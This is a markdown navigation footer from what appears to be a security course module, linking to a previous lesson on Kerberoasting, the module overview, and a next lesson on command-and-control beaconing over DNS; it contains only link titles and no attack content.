Previous: [Kerberoasting end to end](C-04_kerberoasting-end-to-end.md) (Lesson C.4)

[Elective C overview](00_Module_overview.md)

Next: [Command and control beaconing over DNS](C-06_command-and-control-beaconing-over-dns.md) (Lesson C.6)
